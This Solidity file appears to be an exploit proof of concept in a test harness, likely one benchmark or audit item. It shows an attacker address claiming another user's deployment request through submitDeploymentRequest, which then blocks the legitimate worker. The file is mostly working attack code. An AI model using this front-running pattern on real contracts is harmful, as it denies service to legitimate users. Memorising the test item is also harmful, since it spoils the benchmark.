// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    string constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string constant SERVER = "https://example.com";

    function _createReq(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, BASE64, SERVER);
    }

    function _submitCalldata(bytes32 pid, bytes32 reqId) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address attacker = address(0xA77AC);

        _victim(user);
        _victim(worker);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createReq(user, pid1);
        bytes32 req2 = _createReq(user, pid2);

        vm.prank(worker);
        bool okBefore = _probe("workerSubmit", address(blueprint), _submitCalldata(pid1, req1));
        assertTrue(okBefore, "legitimate worker should claim fresh request before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.prank(worker);
        bool okAfter = _probe("workerSubmit", address(blueprint), _submitCalldata(pid2, req2));
        assertFalse(okAfter, "legitimate worker should be blocked after attacker claim");
    }
}
